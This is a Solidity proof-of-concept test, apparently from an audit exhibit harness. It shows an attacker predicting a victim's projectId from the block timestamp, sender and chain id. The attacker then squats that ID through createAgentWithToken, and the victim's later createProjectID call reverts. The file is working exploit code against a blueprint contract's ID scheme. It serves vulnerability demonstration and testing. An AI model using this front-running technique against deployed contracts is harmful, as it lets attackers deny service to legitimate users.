// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_534_L05_r1 is ExhibitHarness {
    address internal constant ATTACKER = address(0xA11CE0);
    address internal constant VICTIM1 = address(0xB0B1);
    address internal constant VICTIM2 = address(0xB0B2);

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _attacker(ATTACKER);
        _victim(VICTIM1);
        _victim(VICTIM2);
        _protocol(address(blueprint));

        _setupPayment();

        // Probe BEFORE: victim1 creates a project at timestamp 1000 -> succeeds
        vm.warp(1000);
        vm.startPrank(VICTIM1);
        bool okBefore = _probe(
            "createProjectID_timestamp_collision",
            address(blueprint),
            abi.encodeWithSelector(blueprint.createProjectID.selector)
        );
        vm.stopPrank();
        assertTrue(okBefore, "legit createProjectID should succeed before attack");

        // Same block timestamp 2000: attacker predicts victim2's projectId and squats it
        vm.warp(2000);
        bytes32 predicted = keccak256(abi.encodePacked(uint256(2000), VICTIM2, block.chainid));
        vm.prank(ATTACKER);
        blueprint.createAgentWithToken(
            predicted, "base64Proposal", address(0), "serverURL", address(mockToken)
        );

        // Probe AFTER: victim2's fresh createProjectID at the same timestamp collides -> reverts
        vm.startPrank(VICTIM2);
        bool okAfter = _probe(
            "createProjectID_timestamp_collision",
            address(blueprint),
            abi.encodeWithSelector(blueprint.createProjectID.selector)
        );
        vm.stopPrank();
        assertFalse(okAfter, "victim2 createProjectID should be blocked by attacker squatting");
    }

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(ATTACKER, 1000e18);
        vm.prank(ATTACKER);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
